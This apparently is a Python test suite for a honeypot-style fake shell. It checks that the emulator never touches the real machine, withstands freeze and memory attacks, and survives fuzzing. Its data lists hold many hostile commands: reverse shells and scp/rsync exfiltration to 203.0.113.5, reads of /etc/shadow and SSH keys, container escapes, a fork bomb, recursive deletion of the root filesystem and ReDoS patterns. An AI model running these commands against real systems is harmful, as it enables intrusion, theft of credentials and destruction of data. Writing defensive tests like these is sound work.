"""Attacks on the fake shell itself.

1. The code may not even import what is needed to reach the real machine.
2. While attack lines run, Python reports every real file, program or
   connection. The list must stay empty.
3. Lines made to freeze or fill the server must end quickly.
4. Thousands of random lines must never cause an unexpected error.
"""
import ast
import os
import random
import resource
import subprocess
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import calendar, encodings.idna, fnmatch, hashlib, locale, _strptime     # noqa: E401,E402,F401  loaded before we start watching

from bots import BOTS, script                                            # noqa: E402
from programs import BUILT                                               # noqa: E402
from helper import COMPANY, sit, worked                                          # noqa: E402
from room22 import commands                                              # noqa: E402
from room22.explain import explain                                       # noqa: E402
from room22.families import pieces, shape                                # noqa: E402
from room22.parse import Incomplete, ShellSyntax                         # noqa: E402
from room22.shell import HangUp, Leave, SessionOver, Shell               # noqa: E402

FOLDER = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'room22')
Shell.strict = True
ROLES = ('files', 'web', 'db', 'corp', 'build', 'gpu')
FINE = (Incomplete, ShellSyntax, SessionOver, Leave, HangUp)
# These may touch the real machine: they are the SSH door, the storage, the
# lock and the reports. Everything else is only the fake world.
REAL = {'__init__', '__main__', 'door', 'record', 'vault', 'lock', 'story', 'log', 'room', 'telnet', 'tunnel', 'export', 'bell', 'why'}

touched, watching = [], False


def watch(event, args):
    if watching and event.split('.')[0] in ('open', 'os', 'subprocess', 'socket', 'shutil', 'exec', 'compile', 'ctypes', 'import', 'pty', 'mmap', 'glob', 'tempfile', 'urllib'):
        touched.append((event, str(args)[:120]))


sys.addaudithook(watch)

ESCAPES = [
    'cat ../../../../../../etc/shadow', 'cat /proc/self/environ /proc/self/maps /proc/1/root/etc/passwd', 'ls -laR / > /dev/null',
    'cat /home/ubuntu/.ssh/authorized_keys /home/ubuntu/.ssh/id_ed25519', 'cat /var/www/portfolio/index.html', '`id`; $(id); eval "$(echo id)"',
    'python3 -c "import os; os.system(\'id\')"', 'perl -e "system(1)"', 'echo "__import__(\'os\').system(\'id\')" | python3', 'echo $((__import__))',
    'echo {__class__.__mro__} %(x)s {0.__globals__}', 'printf "%s %n %x {0.__class__}\\n" a b', 'awk \'BEGIN{system("id")}\'', "sed 's/a/b/e' /etc/passwd",
    'curl file:///etc/passwd', 'wget -O- http://169.254.169.254/latest/meta-data/', 'curl http://127.0.0.1:80/', 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1',
    'nc -e /bin/sh 203.0.113.5 4444', 'ln -s / /tmp/r; cat /tmp/r/etc/passwd | head -1', 'ln -s /tmp/a /tmp/b; ln -s /tmp/b /tmp/a; cat /tmp/a',
    'cp /etc/shadow /tmp/s; cat /tmp/s | wc -l', 'mount -o bind / /mnt; chroot /mnt', 'dd if=/dev/sda of=/tmp/x count=1', 'echo x > /etc/passwd; cat /etc/passwd',
    'rm -rf --no-preserve-root /; ls /; cat /etc/passwd', "date '+%99999999d %Q'", 'cat /etc/passwd\0/x', 'export PATH=/tmp; ls; /usr/bin/ls /', 'vim -c ":!id"',
    'find / -exec id \\;', 'find / -name passwd | xargs cat', 'crontab /etc/passwd; crontab -l', 'tar cf - / | head -c 10', 'su ubuntu -c id', 'sudo -u root cat /etc/shadow',
]

NEW = [                                          # the programs that came with version 2
    'python3 -c "import os; os.system(\'id\')"', 'python3 -c "print(open(\'/etc/passwd\').read())"', 'python3 -c "__import__(\'subprocess\').getoutput(\'hostname\')"', 'python3 -c "import socket; socket.create_connection((\'1.1.1.1\', 80))"',
    'python3 -c "().__class__.__bases__[0].__subclasses__()"', 'python3 -c "print(1); exec(\'import os\')"', 'python3 -c "eval(\'__import__(chr(111)+chr(115))\')"', "perl -e 'system(\"id\"); print `hostname`'", "perl -e 'open(F, \"/etc/passwd\"); print <F>'",
    "php -r 'system(\"id\");'", 'gcc -o /tmp/x /etc/passwd; /tmp/x', 'mysql -e "select load_file(\'/etc/passwd\')"', 'mysql -e "select 1 into outfile \'/tmp/x\'"', 'mysql -e "\\! id"', 'docker run -v /:/host --privileged alpine chroot /host cat /etc/shadow',
    'docker exec -it freight-api-1 cat /etc/passwd', 'nsenter -t 1 -m -u -i -n id', 'curl --unix-socket /var/run/docker.sock http://x/containers/json', 'ansible all -m shell -a id', 'git clone file:///etc /tmp/e', 'openssl s_client -connect 1.1.1.1:443', 'openssl enc -in /etc/shadow -base64',
    'ssh -o ProxyCommand="id" x', 'ssh root@127.0.0.1 id', 'scp /etc/shadow root@203.0.113.5:/tmp', 'rsync -a / 203.0.113.5::x', 'tar czf /tmp/x.tgz /etc && tar tzf /tmp/x.tgz | wc -l', 'tar xf /etc/passwd', 'unzip /etc/passwd', 'diff /etc/passwd /etc/group', 'jq . /etc/passwd', 'nmap 127.0.0.1',
    'tcpdump -c 2', 'strace id', 'gdb -p 1', 'crontab -l | sh', 'at now', 'screen -dmS x id', 'nohup id &', 'systemctl show ssh', 'systemctl cat ssh', 'journalctl -n 5', 'dmesg | tail -3', 'redis-cli config set dir /root', 'openssl passwd -1 x', 'ssh-keygen -y -f /root/.ssh/id_ed25519', 'nano /etc/passwd', 'top -bn1',
]

SMALL = ["printf '%s' > /tmp/.s; chmod +x /tmp/.s; /tmp/.s; rm /tmp/.s" % ''.join('\\x%02x' % b for b in raw) for raw in BUILT.values()]      # programs that open files, call home and start a shell

HEAVY = [
    'python3 -c "print(\'x\' * 10**12)"', 'python3 -c "print(9**9**9**9)"', 'python3 -c "[[0] * 9**9] * 9**9"', 'python3 -c "' + '(' * 3000 + '"', "perl -e 'print \"A\" x 999999999999'", 'tar cf /tmp/a /; tar cf /tmp/b / /tmp/a; tar cf /tmp/c / /tmp/a /tmp/b', 'watch -n 0 id', 'sha256sum /*/*/*',
    'mysql -e "' + 'select ' * 3000 + '"', 'for i in $(seq 1 99999); do ssh db-01 id; done', 'docker exec freight-api-1 sh -c "while :; do echo x; done"', 'jq "' + '[' * 3000 + '" /etc/passwd', 'diff /etc/services /etc/passwd', 'cp -r / /tmp/all; cp -r / /tmp/all2; du -sh /tmp', 'openssl enc -base64 -in /dev/zero',
    'for x in (', 'for x in |; do :; done',         # the first one once froze everything
    ':(){ :|:& };:', 'while true; do :; done', 'while :; do echo x; done', 'yes', 'yes | cat | sort | uniq -c', 'x=a; while true; do x=$x$x; done',
    'x=$(yes); y=$x$x$x$x; z=$y$y$y$y$y; echo $z$z$z$z$z$z$z', 'echo {1..99999}{1..99999}{1..99999}', 'echo {a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}',
    'seq 1 999999999', 'printf "%99999999s" x', 'printf "%9999d" 1 2 3 4 5', 'head -c 9999999999 /dev/zero', 'dd if=/dev/zero bs=9G count=9999', 'echo $((9**9**9**9**9)) $((1<<999999999))',
    'echo ' + 'a' * 5000 + '! | grep -E "(a+)+$"', 'echo ' + 'a' * 5000 + '! | grep -P "(a|a)*b"', 'echo ' + 'a' * 5000 + '! | sed "s/\\(a*\\)*b/x/"', 'echo ' + 'a' * 5000 + '! | awk "/(a*)*b/"',
    '[[ ' + 'a' * 5000 + ' =~ (a+)+b ]]', 'echo echo x > /tmp/f; for i in $(seq 1 60); do cat /tmp/f /tmp/f >> /tmp/f; done', 'echo ". /tmp/s" > /tmp/s; . /tmp/s', 'echo "sh /tmp/s" > /tmp/s; sh /tmp/s',
    'f(){ f; }; f', 'f(){ f | f; }; f', 'eval "$(echo eval \\"\\$0\\")"', 'x=\'eval "$x"\'; eval "$x"', '(' * 5000, '$(' * 5000, '`' * 5001, '{ ' * 5000, 'if ' * 5000, '"$(' * 3000, '((((' * 100 + '1',
    'echo $((' + '(' * 400 + '1', 'mkdir -p /tmp/' + 'a/' * 2000, 'ls ' + '/*' * 60, 'ls ' + '*' * 5000, 'for a in /*/*/* ; do for b in /*/*/*; do for c in /*/*/*; do echo $a$b$c; done; done; done',
    'find / | xargs -I{} find / -name {}', 'test ' + '! ' * 3000 + 'a', '[ a -o ' + 'a -a ' * 2000 + 'a ]', 'cat <<E\n' + 'x' * 60000 + '\nE', 'tr "\\000-\\377" "a-z" < /dev/zero', "echo ${x:=" + 'a' * 60000 + '}$x$x$x$x',
    'echo aaaaaaaaaaaaaaaaaaaaaaaaaaaa | tr -s "a-zA-Z" | rev | tac | sort -k99999', 'x=' + 'a' * 60000 + '; echo ${x//a/bbbbbbbbbbbbbbbbbbbb}', 'x=' + 'a' * 60000 + '; echo ${x%%*b*c*d}', 'base64 -d <<< ' + 'A' * 60000,
    'echo ' + '\\x41' * 15000 + ' | xargs -n1 echo', 'touch /tmp/{1..900}; ls /tmp | wc -l', "awk -F'' '{print $1}' /etc/passwd", 'cut -c1-99999999999999 /etc/passwd', 'echo ' + '$(echo ' * 11 + 'x' + ')' * 11,
]


def shell(user='root', role='files'):
    return sit(role, user, tty=True)


def look(sh, line, stdin=''):
    try:
        return ''.join(t for _, t in sh.run(line, stdin)[0])
    except FINE:
        return ''.join(t for _, t in getattr(sh, 'shown', []))


class Safety(unittest.TestCase):
    def test_1_code_cannot_reach_the_machine(self):
        """The fake world has harmless imports only. A new file is checked too, unless it is in REAL."""
        allowed = {'ast', 'base64', 'collections', 'contextlib', 'datetime', 'difflib', 'fnmatch', 'functools', 'hashlib', 'hmac', 'itertools', 'json', 'math', 'operator', 'posixpath', 're', 'secrets', 'shlex', 'signal', 'string', 'textwrap', 'time', 'random',
                   'zlib', 'struct', 'bisect', 'calendar', 'binascii', 'decimal', '_bz2', '_lzma'}      # the last two unpack bytes in memory, they cannot open a file
        names = {f[:-3] for f in os.listdir(FOLDER) if f.endswith('.py')}
        self.assertLessEqual(REAL, names)
        self.assertGreater(len(names - REAL), 15)
        for name in sorted(names - REAL):
            with open(os.path.join(FOLDER, name + '.py'), encoding='utf-8') as f:
                tree = ast.parse(f.read())
            for n in ast.walk(tree):
                if isinstance(n, ast.Import):
                    self.assertLessEqual({a.name for a in n.names}, allowed, name)
                if isinstance(n, ast.ImportFrom) and n.level:                       # and nothing in it uses a file that can
                    self.assertFalse({n.module, *(x.name for x in n.names if not n.module)} & REAL, name)
                if isinstance(n, ast.ImportFrom) and not n.level and [n.module, *(x.name for x in n.names)] != ['asyncio', 'IncompleteReadError']:
                    self.assertIn(n.module, allowed, name)
                if isinstance(n, ast.Call) and isinstance(n.func, ast.Name):
                    self.assertNotIn(n.func.id, {'open', 'exec', 'eval', 'compile', '__import__', 'globals', 'input', 'breakpoint'}, name)

    def test_1c_every_file_can_be_loaded_first(self):
        """Two files that need each other only work in one order, and then a command like "room22 company" stops."""
        code = '''
import importlib, os, sys
for name in sorted(f[:-3] for f in os.listdir('room22') if f.endswith('.py') and f != '__main__.py'):
    for old in [m for m in sys.modules if m.startswith('room22')]:
        del sys.modules[old]
    try:
        importlib.import_module('room22.' + name)
    except ImportError as e:
        print(name, e)
'''
        out = subprocess.run([sys.executable, '-W', 'ignore', '-c', code], cwd=os.path.dirname(FOLDER), capture_output=True, text=True, timeout=150)
        self.assertEqual((out.stdout, out.stderr), ('', ''))

    def test_1b_only_the_bell_may_call_out(self):
        """No file can start a connection or a program, except bell.py, and nobody loads bell.py."""
        out = {'open_connection', 'create_connection', 'open_unix_connection', 'create_datagram_endpoint', 'connect', 'connect_ex', 'sock_connect', 'sendto', 'urlopen', 'getaddrinfo', 'gethostbyname', 'system', 'popen', 'Popen', 'fork', 'execv', 'execve',
               'posix_spawn', 'create_subprocess_exec', 'create_subprocess_shell'}
        for name in sorted(f[:-3] for f in os.listdir(FOLDER) if f.endswith('.py')):
            with open(os.path.join(FOLDER, name + '.py'), encoding='utf-8') as f:
                tree = ast.parse(f.read())
            for n in ast.walk(tree):
                if isinstance(n, (ast.Import, ast.ImportFrom)):
                    used = {a.name.split('.')[0] for a in n.names} | {(getattr(n, 'module', None) or '').split('.')[0]}
                    self.assertFalse(used & {'bell', 'subprocess', 'urllib', 'http', 'requests', 'ctypes'} and not (name in ('lock', 'door') and 'ctypes' in used) and name != 'bell', '%s: %s' % (name, used))
                if isinstance(n, ast.Call) and name != 'bell':
                    called = n.func.attr if isinstance(n.func, ast.Attribute) else getattr(n.func, 'id', '')
                    self.assertNotIn(called, out, '%s, line %d' % (name, n.lineno))

    def test_2_nothing_real_is_touched(self):
        global watching
        lines = ESCAPES + NEW + HEAVY + SMALL + [c for i, b in enumerate(BOTS) for c in script(b, i)] + [n + ' -a x /etc/passwd' for n in commands.COMMANDS]
        real = {'passwd': open('/etc/passwd').read(), 'host': os.uname().nodename}
        watching = True                                      # first: does the watcher itself work?
        open('/etc/hostname').close()
        watching = False
        self.assertEqual([t[0] for t in touched], ['open'])
        touched.clear()
        text = []
        for n, (user, role) in enumerate([('root', 'files'), ('deploy', 'web'), ('root', 'db'), ('deploy', 'corp'), ('root', 'build'), ('root', 'gpu'), ('root', 'router')]):
            sh = shell(user, role)
            look(sh, 'date; ls -l /')                        # load what Python loads late
            for line in lines if n < 2 else ESCAPES + NEW + SMALL:
                watching = True
                try:
                    text.append(look(shell(user, role), line, 'some input\n'))
                finally:
                    watching = False
        self.assertEqual(touched, [])
        text = ''.join(text)
        self.assertNotIn(real['host'], text)
        self.assertNotIn(real['passwd'].splitlines()[-1], text)

    def test_3_heavy_lines_end_quickly(self):
        slow = []
        for line in HEAVY:
            sh, start = shell(), worked()
            out = look(sh, line)
            took = worked() - start
            if took > 1.6:                                   # the limit is 1 second, but the server can be busy: once more
                start = worked()
                look(shell(), line)
                took = worked() - start
            if took > 1.6:                                   # slow twice is really slow
                slow.append((round(took, 2), line[:60]))
            self.assertLessEqual(len(out), 300 * 1024, line[:60])
            self.assertLessEqual(sh.layer.purse.bytes, 2 * 1024 * 1024, line[:60])
        self.assertEqual(slow, [])
        self.assertLess(resource.getrusage(resource.RUSAGE_SELF).ru_maxrss, 170 * 1024)

    def test_4_random_lines(self):
        seed = int(os.environ.get('SEED', time.time()))
        r = random.Random(seed)
        bits = ['|', '||', '&&', ';', '&', '>', '>>', '<', '<<E', '2>&1', '$(', ')', '`', '"', "'", '\\', '{', '}', '(', '((', '))', '$x', '${x', '${x:-', '$((', '\n', ' ', ' ', ' ', '=', 'x=', '*', '?', '[', ']', '[[', ']]', '~',
                '/', '..', '-', '--', '-n', '-rf', '-e', '-c', '-1', '99999999999', '0', '\x00', '\udcff', 'é', '\x1b[31m', 'if', 'then', 'fi', 'for', 'in', 'do', 'done', 'while', 'function', '/etc/passwd', '/tmp/a', '/dev/null', 'x', 'E',
                '%s', '%99d', '\\x41', '/(a+)+/', 's/a/b/', '{1..9}', '{a,b}', '#', '!', '$?', '$@', '$1', ',', ':', '.', '@']
        names = [n for n in list(commands.COMMANDS) + list(commands.BUILTINS) if n not in ('sleep',)]
        end, count, sh = time.time() + float(os.environ.get('FUZZ', 12)), 0, shell()
        while time.time() < end:
            line = ''.join(r.choice(names if r.random() < .3 else bits) + (' ' if r.random() < .5 else '') for _ in range(r.randint(1, 22)))
            count += 1
            if count % 200 == 0:
                sh = shell(r.choice(['root', 'deploy']), r.choice(ROLES))
            try:
                sh.run(line, r.choice(['', 'a b\nc\n', '\x00\udc80']))
            except FINE:
                pass
            except Exception as e:
                self.fail('seed %d, line %r: %s: %s' % (seed, line, type(e).__name__, e))
            explain(line)
            pieces([shape(line)])
        print('%d random lines, seed %d' % (count, seed))


if __name__ == '__main__':
    unittest.main()
